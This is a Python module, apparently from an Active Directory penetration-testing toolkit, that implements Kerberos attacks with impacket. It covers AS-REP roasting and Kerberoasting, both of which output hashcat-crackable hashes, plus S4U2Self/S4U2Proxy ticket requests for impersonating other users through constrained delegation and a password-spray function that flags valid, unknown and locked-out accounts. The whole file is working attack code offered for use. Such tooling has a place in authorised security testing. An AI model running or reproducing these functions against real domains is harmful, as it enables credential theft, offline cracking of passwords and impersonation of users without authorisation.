"""Kerberos AS-REQ/TGS-REQ primitives backing `kerberos.as-reproasting`,
`kerberos.kerberoasting`, `kerberos.password-spray`, `kerberos.get-tgt`,
and `kerberos.get-st` — the same protocol exchanges Impacket's own
GetNPUsers.py/GetUserSPNs.py/getTGT.py/getST.py scripts (and kerbrute's
passwordspray) perform, built on impacket.krb5 directly (ldap3/LdapClient
only ever finds *which* accounts to roast; it has no Kerberos AS-REQ/
TGS-REQ capability of its own).
"""
from __future__ import annotations

import datetime
import random
import struct
from binascii import hexlify, unhexlify
from dataclasses import dataclass
from typing import Optional

from froot.domains.ad.proto.auth import AuthContext

try:
    from pyasn1.codec.der import decoder, encoder
    from pyasn1.type.univ import noValue
    from impacket.krb5 import constants
    from impacket.krb5.asn1 import (
        AP_REQ,
        AS_REP,
        PA_FOR_USER_ENC,
        PA_PAC_OPTIONS,
        TGS_REP,
        TGS_REQ,
        Authenticator,
        Ticket as TicketAsn1,
        seq_set,
        seq_set_iter,
    )
    from impacket.krb5.ccache import CCache
    from impacket.krb5.crypto import _HMACMD5
    from impacket.krb5.kerberosv5 import KerberosError, getKerberosTGS, getKerberosTGT, sendReceive
    from impacket.krb5.types import KerberosTime, Principal, Ticket
    from impacket.ntlm import compute_lmhash, compute_nthash
except ImportError:  # pragma: no cover - exercised only when impacket is absent
    getKerberosTGT = None


class KerberosRoastError(Exception):
    pass


def _require_impacket() -> None:
    if getKerberosTGT is None:
        raise KerberosRoastError(
            "the 'impacket' package is required for Kerberos roasting — pip install impacket"
        )


def _principal(name: str) -> "Principal":
    return Principal(name, type=constants.PrincipalNameType.NT_PRINCIPAL.value)


def asrep_roast_hash(target: str, auth: AuthContext, username: str) -> str:
    """AS-REP roast one account believed to have UF_DONT_REQUIRE_PREAUTH
    set. No credential for THIS account is needed — that's the attack —
    the operator's own `auth` only supplies --dc-ip/-d routing. Raises
    KerberosRoastError (e.g. "preauth required") if the account turns out
    not to be roastable after all."""
    _require_impacket()
    domain = auth.domain.upper()
    kdc_ip = auth.dc_ip or target
    try:
        tgt, _cipher, _key, _session_key = getKerberosTGT(
            _principal(username), "", domain, b"", b"", "", kdcHost=kdc_ip, kerberoast_no_preauth=True,
        )
    except KerberosError as exc:
        raise KerberosRoastError(f"{username}: {exc}") from exc

    as_rep = decoder.decode(tgt, asn1Spec=AS_REP())[0]
    enc_part = as_rep["enc-part"]
    etype = int(enc_part["etype"])
    cipher_bytes = enc_part["cipher"].asOctets()

    if etype in (17, 18):  # aes128/aes256 cts hmac sha1 96
        checksum, data = cipher_bytes[-12:], cipher_bytes[:-12]
        return f"$krb5asrep${etype}${username}${domain}${hexlify(checksum).decode()}${hexlify(data).decode()}"
    # rc4_hmac (23) and des_cbc_md5 (3) share this layout
    return (
        f"$krb5asrep${etype}${username}@{domain}:"
        f"{hexlify(cipher_bytes[:16]).decode()}${hexlify(cipher_bytes[16:]).decode()}"
    )


def _operator_tgt(target: str, auth: AuthContext):
    domain = auth.domain.upper()
    kdc_ip = auth.dc_ip or target
    client_principal = _principal(auth.username)

    if auth.nt_hash:
        return getKerberosTGT(
            client_principal, "", domain, unhexlify(auth.lm_hash), unhexlify(auth.nt_hash_only),
            auth.aes_key or "", kdcHost=kdc_ip,
        )

    password = auth.password or ""
    # Force RC4 first (matches GetUserSPNs.py) — most TGS session tickets
    # come back RC4-encrypted this way, maximizing odds of a crackable
    # hash; fall back to the cleartext password if the KDC rejects it.
    try:
        return getKerberosTGT(
            client_principal, "", domain, compute_lmhash(password), compute_nthash(password),
            auth.aes_key or "", kdcHost=kdc_ip,
        )
    except Exception:
        return getKerberosTGT(client_principal, password, domain, b"", b"", auth.aes_key or "", kdcHost=kdc_ip)


def kerberoast_hash(target: str, auth: AuthContext, target_username: str, target_spn: str) -> str:
    """Kerberoast one SPN-bearing account: get a TGT for the *authenticated
    operator* (`auth`), request a TGS for `target_spn` by the down-level
    logon name (DOMAIN\\sAMAccountName, the same trick GetUserSPNs.py uses
    — the KDC resolves it to the right ticket without us having to parse
    the SPN into service-class/instance parts ourselves), and format the
    ticket's encrypted part as a hashcat `$krb5tgs$` string."""
    _require_impacket()
    domain = auth.domain.upper()
    kdc_ip = auth.dc_ip or target

    try:
        tgt, cipher, _key, session_key = _operator_tgt(target, auth)
    except KerberosError as exc:
        raise KerberosRoastError(f"failed to get a TGT for {auth.principal}: {exc}") from exc

    principal_name = Principal()
    principal_name.type = constants.PrincipalNameType.NT_MS_PRINCIPAL.value
    principal_name.components = [f"{domain}\\{target_username}"]

    try:
        tgs, _cipher, _old_session_key, _session_key = getKerberosTGS(
            principal_name, domain, kdc_ip, tgt, cipher, session_key,
        )
    except KerberosError as exc:
        raise KerberosRoastError(f"failed to get a TGS for {target_spn}: {exc}") from exc

    decoded_tgs = decoder.decode(tgs, asn1Spec=TGS_REP())[0]
    enc_part = decoded_tgs["ticket"]["enc-part"]
    etype = int(enc_part["etype"])
    cipher_bytes = enc_part["cipher"].asOctets()
    realm = str(decoded_tgs["ticket"]["realm"])
    spn_field = target_spn.replace(":", "~")

    if etype in (17, 18):  # aes128/aes256 cts hmac sha1 96
        checksum, data = cipher_bytes[-12:], cipher_bytes[:-12]
        return (
            f"$krb5tgs${etype}${target_username}${realm}$*{spn_field}*$"
            f"{hexlify(checksum).decode()}${hexlify(data).decode()}"
        )
    if etype in (23, 3):  # rc4_hmac, des_cbc_md5
        return (
            f"$krb5tgs${etype}$*{target_username}${realm}${spn_field}*$"
            f"{hexlify(cipher_bytes[:16]).decode()}${hexlify(cipher_bytes[16:]).decode()}"
        )
    raise KerberosRoastError(f"{target_spn}: unsupported ticket etype {etype} for offline cracking")


def get_tgt(target: str, auth: AuthContext, *, service: Optional[str] = None):
    """Request a TGT for the authenticated operator and return
    (ticket, old_session_key) ready for save_ccache() — mirrors Impacket's
    own getTGT.py (password/hash/aesKey only; no PKINIT/certificate
    support, which would need a certificate-handling story this project
    doesn't have yet). `service` requests a Service Ticket directly
    through the AS-REQ instead (getTGT.py's own `-service` flag) — still
    saved the same way, a caller only ever wants to persist whatever came
    back as a ccache.

    Credential priority matches AuthContext's own documented resolution
    order (proto/auth.py's module docstring) minus the Kerberos-ticket
    case, since the whole point here is to not already have one: AES key
    > NT hash > password."""
    _require_impacket()
    domain = auth.domain.upper()
    kdc_ip = auth.dc_ip or target
    client_principal = _principal(auth.username)

    if auth.aes_key:
        lmhash, nthash, password, aes_key = b"", b"", "", auth.aes_key
    elif auth.nt_hash:
        lmhash, nthash, password, aes_key = unhexlify(auth.lm_hash), unhexlify(auth.nt_hash_only), "", ""
    else:
        lmhash, nthash, password, aes_key = b"", b"", auth.password or "", ""

    try:
        tgt, _cipher, old_session_key, _session_key = getKerberosTGT(
            client_principal, password, domain, lmhash, nthash, aes_key, kdcHost=kdc_ip, serverName=service,
        )
    except KerberosError as exc:
        raise KerberosRoastError(f"failed to get a TGT for {auth.principal}: {exc}") from exc
    return tgt, old_session_key


def save_ccache(ticket: bytes, old_session_key, path: str) -> None:
    """Write `ticket`/`old_session_key` (from get_tgt()) to `path` as a
    ccache file — the format `KRB5CCNAME`/-k/--kerberos everywhere in this
    project (auth.py, kerberos_client.py's own callers) expects."""
    ccache = CCache()
    ccache.fromTGT(ticket, old_session_key, old_session_key)
    ccache.saveFile(path)


def save_ccache_tgs(ticket: bytes, old_session_key, path: str) -> None:
    """Like save_ccache(), but for a Service Ticket (from get_st()) —
    CCache's own TGT/TGS constructors store a different type of
    credential internally, so this isn't just save_ccache() under another
    name."""
    ccache = CCache()
    ccache.fromTGS(ticket, old_session_key, old_session_key)
    ccache.saveFile(path)


def _tgs_etypes(cipher) -> tuple:
    # Matches this impacket version's own getKerberosTGS() exactly — there's
    # no public getKerberosTGSRequestEnctypes() helper here to reuse.
    return (
        int(constants.EncryptionTypes.rc4_hmac.value),
        int(constants.EncryptionTypes.des3_cbc_sha1_kd.value),
        int(constants.EncryptionTypes.des_cbc_md5.value),
        int(cipher.enctype),
    )


def _tgs_req_envelope(tgt_ticket: "Ticket", cipher, session_key, decoded_tgt) -> "TGS_REQ":
    """The PA-TGS-REQ/AP-REQ/Authenticator wrapper every TGS-REQ in this
    module needs (plain, S4U2Self, and S4U2Proxy alike) — only the
    `req-body` (sname/options/additional-tickets/etc.) and any extra
    padata differ between them."""
    ap_req = AP_REQ()
    ap_req["pvno"] = 5
    ap_req["msg-type"] = int(constants.ApplicationTagNumbers.AP_REQ.value)
    ap_req["ap-options"] = constants.encodeFlags([])
    seq_set(ap_req, "ticket", tgt_ticket.to_asn1)

    authenticator = Authenticator()
    authenticator["authenticator-vno"] = 5
    authenticator["crealm"] = str(decoded_tgt["crealm"])
    client_name = Principal()
    client_name.from_asn1(decoded_tgt, "crealm", "cname")
    seq_set(authenticator, "cname", client_name.components_to_asn1)
    now = datetime.datetime.now(datetime.timezone.utc)
    authenticator["cusec"] = now.microsecond
    authenticator["ctime"] = KerberosTime.to_asn1(now)

    encrypted_authenticator = cipher.encrypt(session_key, 7, encoder.encode(authenticator), None)
    ap_req["authenticator"] = noValue
    ap_req["authenticator"]["etype"] = cipher.enctype
    ap_req["authenticator"]["cipher"] = encrypted_authenticator

    tgs_req = TGS_REQ()
    tgs_req["pvno"] = 5
    tgs_req["msg-type"] = int(constants.ApplicationTagNumbers.TGS_REQ.value)
    tgs_req["padata"] = noValue
    tgs_req["padata"][0] = noValue
    tgs_req["padata"][0]["padata-type"] = int(constants.PreAuthenticationDataTypes.PA_TGS_REQ.value)
    tgs_req["padata"][0]["padata-value"] = encoder.encode(ap_req)
    return tgs_req


def _s4u2self(auth: AuthContext, domain: str, tgt: bytes, cipher, session_key, impersonate: str) -> bytes:
    """S4U2Self (mirrors getST.py's doS4U, S4U2Self half): ask the KDC for
    a ticket to ourselves on behalf of `impersonate` — the PA-FOR-USER
    padata identifies who to impersonate; the HMAC-MD5 checksum over it is
    keyed with our own TGT session key, which is what proves to the KDC
    that this request really came from us. Returns the raw TGS-REP
    bytes."""
    decoded_tgt = decoder.decode(tgt, asn1Spec=AS_REP())[0]
    tgt_ticket = Ticket()
    tgt_ticket.from_asn1(decoded_tgt["ticket"])

    tgs_req = _tgs_req_envelope(tgt_ticket, cipher, session_key, decoded_tgt)

    impersonated = Principal(impersonate, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    s4u_byte_array = (
        struct.pack("<I", constants.PrincipalNameType.NT_PRINCIPAL.value)
        + impersonate.encode() + domain.encode() + b"Kerberos"
    )
    checksum = _HMACMD5.checksum(session_key, 17, s4u_byte_array)

    pa_for_user = PA_FOR_USER_ENC()
    seq_set(pa_for_user, "userName", impersonated.components_to_asn1)
    pa_for_user["userRealm"] = domain
    pa_for_user["cksum"] = noValue
    pa_for_user["cksum"]["cksumtype"] = int(constants.ChecksumTypes.hmac_md5.value)
    pa_for_user["cksum"]["checksum"] = checksum
    pa_for_user["auth-package"] = "Kerberos"

    tgs_req["padata"][1] = noValue
    tgs_req["padata"][1]["padata-type"] = int(constants.PreAuthenticationDataTypes.PA_FOR_USER.value)
    tgs_req["padata"][1]["padata-value"] = encoder.encode(pa_for_user)

    req_body = seq_set(tgs_req, "req-body")
    req_body["kdc-options"] = constants.encodeFlags(
        [constants.KDCOptions.forwardable.value, constants.KDCOptions.renewable.value,
         constants.KDCOptions.canonicalize.value]
    )
    # Requesting a ticket to ourselves — sname is our own account, not the
    # final target SPN (that's S4U2Proxy's job).
    server_name = Principal(auth.username, type=constants.PrincipalNameType.NT_UNKNOWN.value)
    seq_set(req_body, "sname", server_name.components_to_asn1)
    req_body["realm"] = str(decoded_tgt["crealm"])

    till = datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=1)
    req_body["till"] = KerberosTime.to_asn1(till)
    req_body["nonce"] = random.getrandbits(31)
    seq_set_iter(req_body, "etype", _tgs_etypes(cipher))

    return sendReceive(encoder.encode(tgs_req), domain, auth.dc_ip)


def _s4u2proxy(auth: AuthContext, domain: str, kdc_ip: str, tgt: bytes, cipher, session_key,
               s4u2self_tgs: bytes, spn: str) -> bytes:
    """S4U2Proxy (mirrors getST.py's doS4U, S4U2Proxy half): trade the
    S4U2Self ticket (to ourselves, impersonating someone else) for one to
    `spn`, *as* that someone else — resource-based constrained delegation
    (PA-PAC-OPTIONS) is always requested alongside the legacy
    additional-tickets mechanism, so this works for either kind of
    constrained delegation the target account may have. The KDC refuses
    this outright if the account authenticating here (`auth`) has no
    delegation rights to `spn` at all (KDC_ERR_BADOPTION) or `impersonate`
    doesn't exist (KDC_ERR_S_PRINCIPAL_UNKNOWN)."""
    decoded_tgt = decoder.decode(tgt, asn1Spec=AS_REP())[0]
    tgt_ticket = Ticket()
    tgt_ticket.from_asn1(decoded_tgt["ticket"])
    s4u2self_decoded = decoder.decode(s4u2self_tgs, asn1Spec=TGS_REP())[0]
    s4u2self_ticket = Ticket()
    s4u2self_ticket.from_asn1(s4u2self_decoded["ticket"])

    tgs_req = _tgs_req_envelope(tgt_ticket, cipher, session_key, decoded_tgt)

    pa_pac_options = PA_PAC_OPTIONS()
    pa_pac_options["flags"] = constants.encodeFlags(
        (constants.PAPacOptions.resource_based_constrained_delegation.value,)
    )
    tgs_req["padata"][1] = noValue
    tgs_req["padata"][1]["padata-type"] = int(constants.PreAuthenticationDataTypes.PA_PAC_OPTIONS.value)
    tgs_req["padata"][1]["padata-value"] = encoder.encode(pa_pac_options)

    req_body = seq_set(tgs_req, "req-body")
    req_body["kdc-options"] = constants.encodeFlags(
        [constants.KDCOptions.cname_in_addl_tkt.value, constants.KDCOptions.canonicalize.value,
         constants.KDCOptions.forwardable.value, constants.KDCOptions.renewable.value]
    )
    server_name = Principal(spn, type=constants.PrincipalNameType.NT_SRV_INST.value)
    seq_set(req_body, "sname", server_name.components_to_asn1)
    req_body["realm"] = domain
    seq_set_iter(req_body, "additional-tickets", (s4u2self_ticket.to_asn1(TicketAsn1()),))

    till = datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=1)
    req_body["till"] = KerberosTime.to_asn1(till)
    req_body["nonce"] = random.getrandbits(31)
    seq_set_iter(req_body, "etype", _tgs_etypes(cipher))

    return sendReceive(encoder.encode(tgs_req), domain, kdc_ip)


def get_st(target: str, auth: AuthContext, spn: str, *, impersonate: Optional[str] = None, self_only: bool = False):
    """Request a Service Ticket for `spn` and return (ticket,
    old_session_key) ready for save_ccache(). Mirrors Impacket's getST.py:
      - without `impersonate`: a plain TGS-REQ for the authenticated
        operator's own account.
      - with `impersonate`: S4U2Self (impersonate that user to yourself)
        then S4U2Proxy for `spn` — getST.py's constrained-delegation abuse
        path. Only works if `auth`'s account actually holds constrained
        delegation rights to `spn`; the KDC refuses it otherwise.
      - `self_only=True` stops after S4U2Self (getST.py's `-self`) —
        returns a ticket for yourself *as* `impersonate`, not yet usable
        against `spn`.

    getST.py's other flags (DMSA, U2U, -additional-ticket, -altservice,
    -force-forwardable, -renew) aren't implemented here — niche
    delegation/legacy-crypto-bypass scenarios out of scope for this first
    pass.
    """
    _require_impacket()
    domain = auth.domain.upper()
    kdc_ip = auth.dc_ip or target

    try:
        tgt, cipher, _old_tgt_key, session_key = _operator_tgt(target, auth)

        if impersonate is None:
            server_name = Principal(spn, type=constants.PrincipalNameType.NT_SRV_INST.value)
            tgs, _cipher, old_key, _new_key = getKerberosTGS(server_name, domain, kdc_ip, tgt, cipher, session_key)
            return tgs, old_key

        s4u2self_tgs = _s4u2self(auth, domain, tgt, cipher, session_key, impersonate)
        if self_only:
            return s4u2self_tgs, session_key

        final_tgs = _s4u2proxy(auth, domain, kdc_ip, tgt, cipher, session_key, s4u2self_tgs, spn)
        return final_tgs, session_key
    except KerberosError as exc:
        raise KerberosRoastError(f"failed to get a Service Ticket for {spn}: {exc}") from exc


@dataclass
class SprayResult:
    username: str
    valid: bool
    locked_out: bool = False
    note: str = ""


def check_password(target: str, domain: str, dc_ip: Optional[str], username: str, password: str) -> SprayResult:
    """Test one (username, password) pair via a real Kerberos AS-REQ — the
    same pre-auth probe kerbrute's `passwordspray` uses, so a wrong
    password never gets further than the KDC's own pre-auth check (no
    TGT, no session to clean up). Distinguishes "wrong password" from
    "no such user" and "account locked out/disabled" by KDC error code,
    and only raises KerberosRoastError for a genuine connection/protocol
    failure — every expected authentication outcome comes back as a
    SprayResult instead."""
    _require_impacket()
    kdc_ip = dc_ip or target
    try:
        getKerberosTGT(_principal(username), password, domain.upper(), b"", b"", "", kdcHost=kdc_ip)
    except KerberosError as exc:
        code = exc.getErrorCode()
        if code == constants.ErrorCodes.KDC_ERR_C_PRINCIPAL_UNKNOWN.value:
            return SprayResult(username, valid=False, note="no such user")
        if code == constants.ErrorCodes.KDC_ERR_CLIENT_REVOKED.value:
            return SprayResult(username, valid=False, locked_out=True, note="account locked out or disabled")
        if code == constants.ErrorCodes.KDC_ERR_PREAUTH_FAILED.value:
            return SprayResult(username, valid=False, note="wrong password")
        raise KerberosRoastError(f"{username}: {exc}") from exc
    except Exception as exc:
        raise KerberosRoastError(f"{username}: {exc}") from exc
    return SprayResult(username, valid=True)
